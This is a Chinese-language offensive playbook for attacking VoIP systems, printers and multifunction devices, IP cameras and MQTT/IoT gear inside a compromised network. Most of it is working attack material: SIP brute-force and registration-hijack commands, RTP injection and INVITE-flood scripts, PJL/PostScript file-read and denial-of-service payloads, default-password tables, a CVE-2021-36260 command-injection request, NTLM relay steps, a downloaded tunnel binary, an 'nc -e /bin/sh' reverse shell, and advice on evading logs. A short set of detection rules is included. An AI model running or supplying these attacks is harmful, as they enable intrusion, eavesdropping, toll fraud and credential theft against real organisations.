# VoIP / 打印机 / IoT 边界设备 作战卡

**定位**：原库 VoIP 0 卡、扫描仪 0 卡、打印机仅 1 处提及——本卡补齐这一层：语音、复合机、摄像头、MQTT 网关，是内网里最不设防的四类哑设备。
**用法**：拿到内网第一个 shell 后，先按 §0 在 5060 / 9100 / 554 / 1883 做 10 秒画像，再照 §1–§4 分节往下打；每节末尾给检测特征，蓝队视角可反用。
**上下游**：上游 `credential-lateral/`（凭据重用、SMB 中继），下游 `hardware-firmware/`（固件解包、QEMU、串口），横切 `ot-ics/`（同段交换机的门禁、楼控、电表）。

> 命令按 `10.0.0.0/24` 示例网段书写。`$T` = 目标 IP，`$LHOST` = 攻击机 IP，`$IFACE` = 出网网卡。
> **判据速查**：26 节的前置 / 成功判据 / 失败特征汇总在文末 [判据速查表（全 26 节）](#判据速查表全-26-节)。

---

## 0 · 10 秒画像：端口 → 设备 → 第一手动作

| 端口 | 协议 | 设备画像 | 第一手动作 |
|---|---|---|---|
| 5060/udp,tcp | SIP | IPPBX / 话机 / SBC | `svmap $T`，看回包 `User-Agent` / `Allow` |
| 5061/tcp | SIP-TLS | 同上 | `openssl s_client -connect $T:5061 -quiet 2>/dev/null \| openssl x509 -noout -subject` |
| 5038/tcp | AMI | Asterisk / FreePBX | `nc $T 5038` 后贴 `Action: Login` |
| 8021/tcp | ESL | FreeSWITCH | `fs_cli -H $T -P 8021 -p ClueCon` |
| 8080/tcp | mod_xml_rpc | FreeSWITCH | `curl -s -u freeswitch:works http://$T:8080/webapi/status` |
| 9100/tcp | RAW / JetDirect | 打印机 / 复合机 | `printf '@PJL INFO ID\r\n' \| nc -w 3 $T 9100` |
| 631/tcp | IPP / CUPS | 打印机 / 扫描 | `ipptool -tv ipp://$T/ipp/print get-printer-attributes.test` |
| 554/tcp | RTSP | 摄像头 / NVR | `nmap -p554 --script rtsp-url-brute $T` |
| 37777/tcp | Dahua 私有 | 大华 NVR / DVR | `curl -s "http://$T/cgi-bin/magicBox.cgi?action=getSystemInfo"` |
| 1883/8883 | MQTT(S) | IoT broker | `mosquitto_sub -h $T -t '#' -v` |

判读口径：**401/407 = 服务活着且要认证**（有爆破面）；**200 且带 `Server:` 头 = 版本泄露**；**9100 回 `@PJL` = 直进 §11 文件系统**。

---

## 一、VoIP / SIP

### 1 · 发现

```bash
svmap 10.0.0.0/24                          # 默认 OPTIONS，UDP/5060
svmap -p5060,5061,5080,8060 --fp 10.0.0.0/24   # 指纹模式：User-Agent/Server/Allow/Supported
nmap -sU -p5060 --script sip-methods,sip-enum-users 10.0.0.10
nmap -sU -sV -p 5060,5061,4569,5080 --version-intensity 2 10.0.0.0/24
```

```text
msf> use auxiliary/scanner/sip/options       # 批量 OPTIONS 进 db
msf> set RHOSTS 10.0.0.0/24
msf> run
msf> use auxiliary/scanner/sip/enumerator    # 分机枚举，set MINEXT 1000 / set MAXEXT 1100
```

指纹速判：`User-Agent: friendly-scanner` = 有人在用 sipvicious 扫你；`Server: Asterisk PBX` / `FreeSWITCH` / `Cisco-SIPGateway` / `3CX PhoneSystem` 直接给出后端型号。

### 2 · 扩展枚举

```bash
svwar -e100-999 -m REGISTER udp://10.0.0.10:5060   # 回 401/407 = 分机存在
svwar -e100-999 -m INVITE 10.0.0.10                # 部分 PBX 只在 INVITE 上区分存在性
svwar --template="8%03i" -e1-999 10.0.0.10         # 8 开头三位分机
svwar -e100-999 -m OPTIONS --force 10.0.0.10       # 被限速打断后强制续跑
enumiax -d /usr/share/wordlists/metasploit/unix_users.txt 10.0.0.10   # IAX2 4569/udp
```

响应码分档：`401/407` 存在且需认证 → 走 §3；`403` 存在但被策略挡 → 换 `-m INVITE`；`404` 不存在；超时 = 被 fail2ban 掐了 → 降到 `-t 1`。

### 3 · 密码爆破（含限速）

```bash
svcrack -u1000 -D udp://10.0.0.10:5060                                     # 厂商默认口令集
svcrack -u1000 -d /usr/share/seclists/Passwords/darkweb2017-top10000.txt -t 0.5 10.0.0.10
svcrack -u1000 -r1-9999 -z4 -t 0.3 10.0.0.10                               # 0001..9999 补零
svcrack -u1000 -d pass.txt -n -s sess1 10.0.0.10                           # -n 复用 nonce 提速
```

参数口径：`-t` 是发包间隔（秒），`-t 0.5` ≈ 2 req/s、`-t 0.3` ≈ 3.3 req/s；`-t 0` 把 Asterisk 的 `pjsip` worker 打满、日志暴涨，等于自曝。`-z` 补零位数，`-r` 数字区间，`-p` 多端口，`-6` 走 IPv6，`--maximumtime` 控制无响应弃守时长。

零流量路线（抓一次包，离线无限速）：

```bash
sipdump -i $IFACE logins.dump                 # 实时抓 401 挑战 + 带 Authorization 的 REGISTER 对
sipdump -p capture.pcap logins.dump           # 离线从 pcap 提取
sipcrack -w /usr/share/seclists/Passwords/rockyou.txt logins.dump
```

### 4 · 呼叫劫持 / 监听 / 音频还原

```bash
tcpdump -i $IFACE -s0 -w voip.pcap 'udp portrange 10000-20000 or port 5060'
tshark -r voip.pcap -q -z rtp,streams                                      # SSRC/编码/包数/时长
sox -t raw -r 8000 -c 1 -e mu-law s1.raw s1.wav                            # G.711U；A-law 换 -e a-law
```

Wireshark GUI 等价路径：`Telephony → RTP → RTP Player` → 勾流 → `Play Streams`；`Save Audio…` 在 4.x 直接落 `.au`，`sox s.au s.wav` 转格式。往活会话塞音（RTP 注入）：

```python
from scapy.all import IP, UDP, Raw, send
data = open("s1.raw","rb").read()                 # G.711 20ms = 160 字节
for i in range(0, len(data), 160):
    hdr = b"\x80\x00" + ((i//160) & 0xFFFF).to_bytes(2,"big") + (i*8).to_bytes(4,"big") + b"\x12\x34\x56\x78"
    send(IP(dst="10.0.0.20")/UDP(sport=40000, dport=40002)/Raw(load=hdr+data[i:i+160]))
```

无认证 INVITE 盯话机（来电伪造 / 骚扰）：`sipsak -f invite.txt -s sip:1000@10.0.0.20 -H 10.0.0.20`，挂断 `sipsak -f bye.txt -s sip:1000@10.0.0.20`。

### 5 · SIP 层攻击

**svcrash 的真实语义**：利用 svwar/svcrack 解析缺陷，**打的是正在扫你的扫描器**，不是打 PBX。

```bash
svcrash.py --auto                        # 盯本机 Asterisk full log，发现扫描即自动回打
svcrash.py -d 10.0.0.66 -p 5060          # 手动指定扫描器 IP:端口
svcrash.py -d 10.0.0.66 -b               # 扫描器源端口未知时爆破端口
```

**INVITE 泛洪**：SIPp 自写场景，UA 与 Call-ID 全可控（`/tmp/flood.xml`）；REGISTER 泛洪同理，把首行换成 `REGISTER sip:10.0.0.10 SIP/2.0`、`CSeq: [cseq] REGISTER`、去掉 `To` 里的被叫用户：

```xml
<?xml version="1.0" encoding="ISO-8859-1" ?><!DOCTYPE scenario SYSTEM "sipp.dtd">
<scenario name="invite_flood"><send retrans="500"><![CDATA[
INVITE sip:1000@[remote_ip]:[remote_port] SIP/2.0
Via: SIP/2.0/[transport] [local_ip]:[local_port];branch=z9hG4bK[call_number]
From: "IT" <sip:1000@[local_ip]>;tag=[call_number]
To: <sip:1000@[remote_ip]>
Call-ID: [call_id]
CSeq: 1 INVITE
Contact: <sip:1000@[local_ip]:[local_port]>
User-Agent: Cisco-CP7960G/8.0
Content-Length: 0

]]></send></scenario>
```

```bash
sipp 10.0.0.10:5060 -sf /tmp/flood.xml -m 20000 -r 500 -rp 1000 -l 2000 -d 10000 -bg
# -m 总呼数 / -r 每秒呼 / -rp 速率周期(ms) / -l 并发上限 / -d 停留(ms) / -bg 后台
```

注册劫持（抢占分机、接管来电）：

```bash
sipsak -U -s sip:1000@10.0.0.10 -a '<pass>' -u 1000 -x 3600     # 用已知口令注册同一 AOR
printf 'REGISTER sip:10.0.0.10 SIP/2.0\r\nVia: SIP/2.0/UDP 10.0.0.5:5060;branch=z9hG4bK1\r\nFrom: <sip:1000@10.0.0.10>;tag=1\r\nTo: <sip:1000@10.0.0.10>\r\nCall-ID: 1@10.0.0.5\r\nCSeq: 1 REGISTER\r\nContact: <sip:1000@10.0.0.5:5060>\r\nExpires: 3600\r\nContent-Length: 0\r\n\r\n' | nc -w 3 -u 10.0.0.10 5060
# 先发一次拿 401 + WWW-Authenticate，带该 nonce 的 Authorization 重发
```

要点：`Expires` 拉到 3600–86400 把原话机顶掉；`Contact` 指到自己后 `sipp -sn uas` 起个 UAS 就能接听、录音、放音。语音社工：`msf> use auxiliary/voip/sip_invite_spoof` → `set SRCADDR 1000` / `set EXTENSION 1001` / `set MSG "IT 部门，请回拨 9000"`。

### 6 · Asterisk / FreeSWITCH 服务面

```bash
# AMI 5038：默认 admin/amp111（FreePBX），真敞口是 manager.conf 的 permit=0.0.0.0/0.0.0.0
printf 'Action: Login\r\nUsername: admin\r\nSecret: amp111\r\n\r\n' | nc -w 3 10.0.0.10 5038
printf 'Action: Login\r\nUsername: admin\r\nSecret: amp111\r\n\r\nAction: Originate\r\nChannel: PJSIP/1000\r\nContext: from-internal\r\nExten: 100\r\nPriority: 1\r\nCallerID: "IT" <1000>\r\nAsync: true\r\n\r\nAction: Logoff\r\n\r\n' | nc -w 6 10.0.0.10 5038
curl -s http://10.0.0.10:8088/ari/asterisk/info -u asterisk:asterisk   # ARI 8088 信息面
# ESL 8021：默认 ClueCon（conf/autoload_configs/event_socket.conf.xml）
fs_cli -H 10.0.0.10 -P 8021 -p ClueCon
originate user/1000 &echo
# mod_xml_rpc 8080：默认 freeswitch:works（conf/autoload_configs/xml_rpc.conf.xml）
curl -s -u freeswitch:works 'http://10.0.0.10:8080/webapi/status'          # 只读状态
curl -s -u freeswitch:works 'http://10.0.0.10:8080/xml_rpc?api+status'     # 查询串当 fs_cli 命令执行
curl -s -u freeswitch:works --path-as-is 'http://10.0.0.10:8080/xml_handler/../../../../etc/passwd'
```

`Exten: 100` 指到攻击机 UAS → 分机一接通就进你的语音树；`*43` 是 echo test、`*98` 直落语音信箱，用来确认确实打通。三个 handler 分工：`webapi` 只读；`xml_rpc` 把查询串当 `fs_cli` 命令执行（`?bgapi+originate+...` 起呼叫、`?api+reloadxml` 打断服务）；`xml_handler` 按路径取文件。FreeSWITCH 默认分机 `1000`–`1019`、口令取 `conf/vars.xml` 的 `default_password`（出厂 `1234`）：

```bash
pjsua --id sip:1000@10.0.0.10 --registrar sip:10.0.0.10 --realm '*' --username 1000 --password 1234 --play-file hello.wav
```

5060 上还有条重活：本库已收 `hermes-skills/security/cve-2026-116779-freeswitch-sip-message-rce`（CVSS 9.8，CISA KEV 在野），SIP MESSAGE 未授权 RCE——先打这个，比猜口令快。

### 7 · 话机硬件：默认口令 + 配置文件凭据

| 厂商 | 默认账号 / 口令 | 厂商 | 默认账号 / 口令 |
|---|---|---|---|
| Yealink | `admin` / `admin` | Avaya 96xx | `admin` / `admin`（`27238` 提权菜单） |
| Grandstream | `admin` / `admin` | Fanvil | `admin` / `admin` |
| Snom | `admin` / `admin`（旧 `0000`） | Aastra / Mitel | `admin` / `22222` |
| Polycom VVX | `Polycom` / `456` | Panasonic KX-UT | `admin` / `adminpass` |
| Cisco SPA | `admin` / 空 或 `cisco` / `cisco` | Unify OpenStage | `admin` / `123456` |

```bash
curl -s --digest -u admin:admin http://10.0.0.20/ -o page.html && grep -iE 'password|authname|sipserver' page.html
```

配置文件字段（认准这几个）：Yealink `account.1.auth_name` / `account.1.password` / `account.1.sip_server.1.address`；Snom `<auth_pass>` / `<user_pname>`；Polycom `reg.1.auth.userId` / `reg.1.auth.password`；Cisco `uid` / `pwd` / `proxy`；Grandstream `<authID>` / `<authPass>`。web 的「配置文件导出/备份」一按，明文 XML 全在里面。

### 8 · 从 VoIP 打到内网

```bash
nmap -sU -p69 --script tftp-enum 10.0.0.5
tftp 10.0.0.5 -c get y000000000046.cfg            # Yealink 公共配置
tftp 10.0.0.5 -c get 0015650a1b2c.cfg             # 按 MAC 命名的账号配置
tftp 10.0.0.5 -c get phone1.cfg                   # Polycom；Cisco 用 SEP001122334455.cnf.xml
# 话机 PC 口桥接数据 VLAN：从话机后面插网线等价于接入办公网
# DHCP option 66 劫持：把 provisioning 指到自己，全楼话机重注册送凭据
dnsmasq --interface=$IFACE --port=0 --dhcp-range=10.0.100.200,10.0.100.220,1h --dhcp-option=66,"10.0.0.5"
```

拿到 provisioning 根 = 拿到全楼话机的 SIP 中继账号（中继能外呼 = 冒充总机打国际长途）。话机做 SSRF/探活：Yealink 的 `Action URL`、Snom 的 `Remote Phonebook`、Cisco 的 `directory URL` 都由话机主动发 HTTP → 指到 `http://10.0.0.5:8080/hit` 看回连，指到 `http://10.0.0.1:80` 从语音 VLAN 侧探内网（路由策略与办公网不同）。

### 9 · 检测（VoIP）

- Asterisk：`/var/log/asterisk/security` 里 `failed to authenticate` / `No matching peer found` / `Wrong password` 成串；`full` 里出现 `friendly-scanner`、`sundayddr`、`sipvicious` 直接定性为扫描。
- FreeSWITCH：`freeswitch.log` 中 `SIP auth challenge` 速率突增、`sofia_reg.c` 401 连环；FreePBX 看 `fail2ban.log` 里 `asterisk-iptables` 命中数。

```text
alert sip any any -> any 5060 (msg:"SIP scanner UA friendly-scanner"; flow:stateless; content:"friendly-scanner"; nocase; sid:4000001; rev:1;)
alert sip any any -> any 5060 (msg:"SIP REGISTER flood"; flow:stateless; content:"REGISTER"; threshold:type both,track by_src,count 20,seconds 1; sid:4000002; rev:1;)
```

规避：① 先读 `/etc/asterisk/logger.conf`，`security =>` 全开时任何认证失败都留痕，此时只打话机（本地日志没人看）；② 换方法（`svmap -m INVITE`）+ 应用层限速（`-t 0.5`）；③ SIPp 自写场景完全控制 `User-Agent`（伪装 `Cisco-CP7960G/8.0`）躲 UA 指纹；④ 爆破走离线路线，线上零失败包。

---

## 二、打印机 / 复合机

### 10 · 识别

```bash
nmap -sS -p 9100,631,515,80,443,161,427,3702,5357 -Pn 10.0.0.0/24 -oG prn.gnmap
nmap -p9100 --script pjl-ready-message 10.0.0.20          # 回 READY/ID 即 9100 可写
python3 pret.py 10.0.0.20 printer                          # 定语言 + 型号；pjl/ps/pcl 进对应 shell
printf '\x1b%-12345X@PJL INFO ID\r\n@PJL INFO STATUS\r\n\x1b%-12345X\r\n' | nc -w 3 10.0.0.20 9100
ipptool -tv ipp://10.0.0.20/ipp/print get-printer-attributes.test
printf '\x03queue\n' | nc -w 3 10.0.0.20 515               # LPD 队列状态
snmpwalk -v2c -c public 10.0.0.20 1.3.6.1.2.1.43.5.1.1.1   # prtGeneralPrinterName
snmpwalk -v2c -c public 10.0.0.20 1.3.6.1.4.1.11.2.3.9.1   # HP 型号/序列号
```

### 11 · PJL / PS 语言注入

```text
@PJL INFO ID
@PJL FSDIRLIST NAME="0:\" ENTRY=1 COUNT=200
@PJL FSUPLOAD NAME="0:\..\..\..\Windows\win.ini" OFFSET=0 SIZE=1024
@PJL FSDOWNLOAD NAME="0:\..\..\..\Windows\Temp\a.bat" SIZE=42
@PJL RDYMSG DISPLAY="rebooting"
```

`0:` 是打印机自身文件系统，`..\..\..` 穿到宿主 Windows 卷。**`FSUPLOAD` 读、`FSDOWNLOAD` 写**，这是 PJL 面唯一有实质产出的原语；写入的文件要能被加载（启动项、驱动目录、计划任务落地目录）才算真落地。PRET 里的短命令：

```text
pjl> info
pjl> ls ../../Windows/
pjl> get ../../Windows/win.ini
pjl> put shell.exe ../../Windows/Temp/shell.exe
```

### 12 · PostScript 攻击

```postscript
%!PS
{ } loop                                        % 解释器 100% CPU，面板冻结、队列堵死
(/etc/passwd) (r) file 4096 string readstring pop =                     % 读文件（解释器默认关 SAFER）
(0:\\..\\..\\..\\Windows\\win.ini) (r) file 4096 string readstring pop =
(0:\\..\\..\\..\\Windows\\Temp\\ps.txt) (w) file dup (owned) writestring closefile
```

投递：`printf '%%!PS\n{ } loop\n' | nc -w 2 10.0.0.20 9100`，或 `python3 pret.py 10.0.0.20 ps` 后 `exec payload.ps`。

### 13 · 打印任务窃取

```bash
tcpdump -i $IFACE -A -s0 'tcp port 9100' > jobs.txt          # JetDirect 明文 PCL/PS
tcpdump -i $IFACE -s0 -w ipp.pcap 'tcp port 631'
tshark -r ipp.pcap -Y 'http.request.method=="POST"' -T fields -e http.request.uri
```

IPP 的文档体是二进制 `document` 属性：Wireshark `File → Export Objects → HTTP` 一键捞 PDF/PS/JPG。9100 抓到的 PCL/PS 文字段未压缩，`strings` 读到合同金额、身份证号。

### 14 · 凭据

| 厂商 | 默认账号 / 口令 | 入口 |
|---|---|---|
| HP | `admin` / `admin`、`admin` / 序列号 | `/hp/device/this.LCDispatcher` |
| Ricoh | `admin` / 空、`supervisor` / 空 | `/web/entry/en/websys/webArch/mainFrame.cgi` |
| Xerox | `admin` / `1111` | `/properties/authentication/login.php` |
| Konica Minolta | `admin` / `12345678` | `/wcd/index.html` |
| Kyocera | `Admin` / `Admin` | `/startwlm/Start_Wlm.htm` |
| Brother / Sharp | `admin` / `access`、`admin` / `admin` | `/general/status.html`、`/login.html` |
| Canon / Epson | `admin` / `7654321`、`EPSONWEB` / 序列号 | `/login.html`、`/PRESENTATION/HTML/TOP/PRTINFO.HTML` |

三条真凭据路径：**LDAP 集成配置**（web 的「用户认证/LDAP 设置」页回显绑定 DN 与口令：`curl -s -b cookie.txt http://10.0.0.20/hp/device/ldapConfig | grep -iE 'bind|pass'`）；**Scan-to-SMB 凭据**（地址簿里 `\\fileserver\scan` + `DOMAIN\svc-scan` + 明文口令，Ricoh 通讯簿可整表导 CSV，HP 在 `/hp/device/scanToFolder`）；**PJL 读配置文件**（`@PJL FSDIRLIST NAME="0:\..\..\..\ProgramData\"` 逐层找厂商目录再 `FSUPLOAD` 拉 `DeviceConfig.xml`，`Windows\System32\spool\` 下驱动 ini 里也有 UNC 与账号）。

### 15 · 横向跳板

打印机加域 + 内建 SMB 客户端（Scan-to-Folder、传真归档、从 UNC 拉固件）→ 它是**发起方**，能主动向你认证：

```bash
responder -I $IFACE -wv                                   # 收打印机的 NetNTLMv2
hashcat -m 5600 ntlmv2.txt rockyou.txt -O                 # 离线爆破
ntlmrelayx.py -tf smb_targets.txt -smb2support            # 或中继到无签名主机
snmpset -v2c -c private 10.0.0.20 1.3.6.1.4.1.11.2.3.9.1.1.1.0 s "pwned"   # SNMP 可写 → 改交换机
```

打印机的服务账号（`svc-print`、`scanuser`）常年在线、口令极少轮换，抓到一个等于拿到可持续的域内立足点。

### 16 · Praeda：批量提取

```bash
git clone https://github.com/percx/Praeda && cd Praeda && perl praeda.pl -h
perl praeda.pl -s 10.0.0.0/24 -p 80,443,9100 -o ./praeda-out    # -s 网段
perl praeda.pl -f prn_targets.txt -p 9100 -o ./praeda-out        # -f 目标清单
```

产出：型号、序列号、固件版本、页面计数、耗材、地址簿、部分机型的配置副本——直接喂给 §11 的 `FSUPLOAD` 做定向深读。

### 17 · 检测（打印机）

- 9100 上出现 `@PJL`、UEL `1b 25 2d 31 32 33 34 35 58`，且发生在非打印时段 → PRET 特征。
- 固件异常：web 固件上传接口（HP `/hp/device/firmware`、Ricoh 的 `fwu`）非工作时段调用、设备重启计数 +1、`@PJL USTATUS` 流里出现异常 `CODE=`。
- syslog 常发到 `udp/514`（打印机里的远程日志），蓝队从这里直接看到 PJL 会话。

```text
alert tcp any any -> any 9100 (msg:"PJL FSUPLOAD/FSDOWNLOAD"; flow:to_server,established; content:"@PJL FS"; nocase; content:"LOAD"; nocase; sid:4000011; rev:1;)
alert tcp any any -> any 9100 (msg:"PostScript infinite loop DoS"; flow:to_server,established; content:"{ } loop"; sid:4000012; rev:1;)
```

规避：① 把 PJL 夹进正常打印任务（先 `@PJL ENTER LANGUAGE=PCL` 再补 `FSQUERY`），单包低频；② `FSUPLOAD` 用 `OFFSET=` 分块读，不一次拉大文件；③ 走 631 IPP 封装 PJL（`document-format` 指定 PJL），绕开只盯 9100 的规则。

---

## 三、IoT 与消费级设备

### 18 · 发现

```text
Shodan: port:554 has_screenshot:true
Shodan: port:554 country:CN "Server: Hikvision"
Shodan: product:"Hikvision IP Camera"
Shodan: port:37777   port:1883 "MQTT Connection Code"   port:9100 "HP" country:CN
FOFA:   protocol="rtsp" && country="CN"
FOFA:   app="Hikvision-Webs"   body="Dahua" && port="37777"
```

```bash
shodan search 'port:554 has_screenshot:true country:CN' --fields ip_str,port,org,hostnames --limit 200
censys search 'services.service_name: RTSP' --index-type hosts
nmap -Pn -p 554,8554,37777,8000,8080,1883,8883,5683,1900,3702,49152 10.0.0.0/24 --open -oG iot.gnmap
cameradar -t 10.0.0.0/24 -p 554                     # 探测 + 默认路由/口令爆破
```

ONVIF 发现走 WS-Discovery（UDP 3702 组播），一行发探针（`$PROBE` 为含 `NetworkVideoTransmitter` 的 Probe 信封）：

```bash
printf '%s' "$PROBE" | socat - UDP-DATAGRAM:239.255.255.250:3702,broadcast,reuseaddr
```

### 19 · 摄像头 / NVR

| 厂商 | 主码流 | 子码流 |
|---|---|---|
| 海康 Hikvision | `/Streaming/Channels/101` | `/Streaming/Channels/102` |
| 海康 OEM(H264) | `/h264/ch1/main/av_stream` | `/h264/ch1/sub/av_stream` |
| 大华 Dahua | `/cam/realmonitor?channel=1&subtype=0` | `...&subtype=1` |
| 宇视 Uniview | `/media/video1` | `/media/video2` |
| Axis / Vivotek / TP-Link / 通用老款 | `/axis-media/media.amp`、`/live.sdp`、`/stream1`、`/11`、`/av0_0` | `?resolution=640x480`、`/live2.sdp`、`/stream2`、`/12` |

```bash
ffmpeg -rtsp_transport tcp -i 'rtsp://admin:pass@10.0.0.20:554/Streaming/Channels/101' -t 5 -y shot.jpg
```

```python
from onvif import ONVIFCamera
c = ONVIFCamera('10.0.0.20', 80, 'admin', 'admin')
print(c.devicemgmt.GetDeviceInformation())        # 厂商/型号/固件版本
print(c.devicemgmt.GetUsers())                     # 全设备用户表
print([p.token for p in c.media.GetProfiles()])
print(c.media.GetStreamUri({'StreamSetup':{'Stream':'RTP-Unicast',
      'Transport':{'Protocol':'RTSP'}},'ProfileToken':'Profile_1'}))
```

```bash
curl -s "http://10.0.0.20/cgi-bin/magicBox.cgi?action=getSystemInfo"     # 大华未授权信息泄露
curl -s -X PUT "http://10.0.0.20/SDK/webLanguage" \
  --data-binary '<?xml version="1.0" encoding="UTF-8"?><language>$(id>/var/www/html/o.txt)</language>'
curl -s http://10.0.0.20/o.txt                                            # CVE-2021-36260 回显
```

### 20 · 默认口令表（IoT 常用 20 条）

| # | 账号 / 口令 | 指向 | # | 账号 / 口令 | 指向 |
|---|---|---|---|---|---|
| 1 | `admin` / `admin` | 通用、海康老固件 | 11 | `root` / `klv123` | 雄迈 XM |
| 2 | `admin` / `12345` | 海康 | 12 | `root` / `54321` | 雄迈 XM |
| 3 | `admin` / `888888` | 大华旧固件 | 13 | `root` / `888888` | 通用嵌入式 |
| 4 | `admin` / `admin12345` | 通用 OEM | 14 | `root` / `root` | 开发板 / 网关 |
| 5 | `admin` / `123456` | 通用 OEM / NVR | 15 | `admin` / `tlJwpbo6` | TP-Link IPC |
| 6 | `admin` / 空 | 部分宇视、部分 IPC | 16 | `admin` / `meinsm` | 宇视 Uniview |
| 7 | `root` / `vizxv` | 大华 OEM（XM 系） | 17 | `service` / `service` | 部分 NVR |
| 8 | `root` / `xmhdipc` | 雄迈 XM | 18 | `supervisor` / `supervisor` | 部分 DVR |
| 9 | `root` / `xc3511` | 雄迈 XM | 19 | `support` / `support` | OEM 维护账号 |
| 10 | `root` / `jvbzd` | 雄迈 XM | 20 | `admin` / `password` | 通用弱口令首选 |

命中路径：`rtsp://user:pass@`、`/cgi-bin/`、`/ISAPI/System/deviceInfo`（海康）、`/RPC2`（大华 ONVIF）、web 登录表单。批量验证用 `cameradar` 或 `nmap --script rtsp-url-brute --script-args 'rtsp-url-brute.urlfile=paths.txt'`。

### 21 · MQTT（1883 / 8883）

```bash
mosquitto_sub -h 10.0.0.30 -p 1883 -t '#' -v -V mqttv311      # 无认证订阅全部主题
mosquitto_sub -h 10.0.0.30 -t '$SYS/#' -v                     # broker 自身指标
mosquitto_sub -h 10.0.0.30 -p 8883 --cafile ca.pem -t '#' -v   # MQTTS
nmap -p1883 --script mqtt-subscribe 10.0.0.30
```

`#` 全订阅能读到的实料：门锁/继电器状态、电表读数、设备序列号与固件版本、移动侦测事件、`zigbee2mqtt/bridge/info` 的完整设备表、`homeassistant/+/+/config` 里的 broker 账号（部分部署把口令写进 discovery 主题）。写权限（`/set` 后缀）等于物理控制。

```bash
git clone https://github.com/akamai-threat-research/mqtt-pwn && cd mqtt-pwn && pip3 install -r requirements.txt
python3 mqtt_pwn.py                   # 进来后：connect -h 10.0.0.30 -p 1883 → discover → run
```

### 22 · CoAP / UPnP

```bash
coap-client -m get coap://10.0.0.40/.well-known/core          # 资源发现（RFC 6690）
coap-client -m get coap://10.0.0.40:5683/sys/status
coap-client -m put -e '1' coap://10.0.0.40/actuator/relay
coap-client -m post -e '{"cmd":"reboot"}' coap://10.0.0.40/manage
upnpc -l                                             # 列现有映射：外网端口 → 内网主机
upnpc -a 10.0.0.5 22 2222 TCP 3600                   # 自己加一条（打过 NAT）
miranda                                              # 交互式 UPnP：msearch → host list → host get 0
# miranda 里调服务：host send 0 WANIPConnection AddPortMapping
```

### 23 · 固件

```bash
binwalk -Me fw.bin                       # 递归解包（squashfs/cramfs/ubifs）
binwalk -A fw.bin                        # 架构识别 → 决定 QEMU 用哪套
grep -rniE 'password|passwd|BEGIN RSA|BEGIN PRIVATE' _fw.bin.extracted/squashfs-root/etc | head -50
```

完整流程（模拟运行、串口、UART/JTAG、签名校验绕过）走 `hardware-firmware/` 卡；本卡负责取料：型号 → 支持页 → `firmware.bin` / `.rfu`（HP）/ `.fwu`（Ricoh）。

### 24 · IoT 打到内网

```bash
# NVR 是全楼凭据仓库：一次拉出所有通道口令、FTP 账号、DDNS 密钥、SMTP 口令
curl -s "http://10.0.0.21/cgi-bin/configManager.cgi?action=getConfig&name=All" > nvr_all.txt
grep -iE 'Password|UserName|FTP|DDNS|Email' nvr_all.txt
chisel server -p 9001 --reverse                                             # 设备侧隧道，攻击机起
wget http://10.0.0.5:9001/chisel -O /tmp/c && chmod +x /tmp/c && /tmp/c client 10.0.0.5:9001 R:socks
nc -e /bin/sh 10.0.0.5 4444                                                 # 只有 nc 时的反向 shell
```

- **双网卡/双 VLAN**：NVR 一块口在摄像头 VLAN（PoE 直连）、一块口在办公网，从办公网进的 shell 能摸到全部摄像头，而摄像头段没有主机级防护。
- **摄像头里的第三方凭据**：FTP 上传（报警截图）、SMB 备份、SMTP 报警邮件、DDNS——每条都是一组明文账号，指向 VLAN 之外的文件服务器。
- **再往下一跳**：门禁、楼控、电表常与摄像头共用 PoE 交换机 → 转 `ot-ics/` 的 Modbus / BACnet 面。

---

## 四、统一入口：从外网到内网

### 25 · 外网暴露面测绘

```bash
curl -s "https://fofa.info/api/v1/search/all?email=$FOFA_EMAIL&key=$FOFA_KEY&size=100&fields=host,ip,port,title&qbase64=$(printf 'app="Hikvision-Webs"' | base64 -w0)"
censys search 'services.port: 1883 and services.transport_protocol: TCP' --index-type hosts
nuclei -l rtsp.txt -t http/cves/ -severity critical,high -o nuclei_iot.txt
nuclei -l prn_ext.txt -t http/exposures/ -o nuclei_prn.txt
```

三条自查口径：`554+8000+37777` 同开 = 国产 NVR；`9100+631+515` 同开 = 复合机；`5060+5061+8088` 同开 = IPPBX 带 web 管理面。命中任一条即进对应分节。

### 26 · "最弱一环"优先级

| 优先级 | 面 | 拿到什么 | 噪声 | 备注 |
|---|---|---|---|---|
| P0 | 无认证 MQTT `#` 订阅 | 设备状态、继电器控制、broker 凭据 | 极低（纯读） | 不动设备即出情报 |
| P0 | 9100 `@PJL FSUPLOAD` | 宿主卷文件、配置里的域账号 | 低 | 打印机文件系统直接落地 |
| P1 | RTSP 弱口令/未授权 | 实时画面、NVR 全通道凭据 | 低 | 单流抓 5 秒帧即取证 |
| P1 | TFTP provisioning 目录 | 全楼话机 SIP 中继账号 | 低（一次 GET） | 中继账号能外呼 |
| P2 | AMI 5038 / ESL 8021 默认口令 | 任意分机外呼、通话录音 | 中（呼叫会响铃） | 一次 Originate 即暴露 |
| P2 | 打印机 web 默认口令 | LDAP/SMB 绑定账号 | 中（登录日志） | 拿域账号比拿 shell 值钱 |
| P3 | 摄像头固件 CVE（36260 等） | root shell | 高（设备重启/崩溃） | 只在无其它路时用 |
| P3 | SIP 口令爆破 | 分机口令 | 高（security 日志刷屏） | 优先走 sipdump 离线路线 |

排序逻辑：**只读 > 只写一个字节 > 触发呼叫 > 重启设备 > 爆破**。同一目标先做只读那一档，榨干情报再上有噪声的手法。

---

## 五、工具清单表

| 名称 | GitHub / 源码 | 用途 | 协议 / 端口 |
|---|---|---|---|
| sipvicious (svmap/svwar/svcrack/svcrash) | <https://github.com/EnableSecurity/sipvicious> | SIP 发现、分机枚举、口令爆破、反制扫描器 | SIP 5060/5061 |
| sipsak | <https://github.com/nils-ohlmeier/sipsak> | 单发 OPTIONS/INVITE/REGISTER、注册劫持 | SIP 5060 |
| SIPp | <https://github.com/SIPp/sipp> | INVITE/REGISTER 泛洪、UAS/UAC 场景 | SIP 5060 |
| pjsua | <https://github.com/pjsip/pjproject> | 命令行软电话，验证凭据/接听 | SIP 5060 + RTP |
| enumiax | <https://gitlab.com/kalilinux/packages/enumiax>（Kali 打包源） | IAX2 用户名枚举 | IAX2 4569/udp |
| sipcrack / sipdump | <https://gitlab.com/kalilinux/packages/sipcrack>（Kali 打包源） | 抓 SIP 摘要认证、离线爆破 | SIP 5060 |
| rtpbreak | <https://gitlab.com/kalilinux/packages/rtpbreak>（Kali 打包源） | RTP 流自动切分落盘 | RTP 10000-20000 |
| Wireshark / tshark | <https://github.com/wireshark/wireshark> | RTP 播放、导出音频、SIP 会话还原 | SIP / RTP |
| Scapy | <https://github.com/secdev/scapy> | 手搓 RTP 包做语音注入 | RTP |
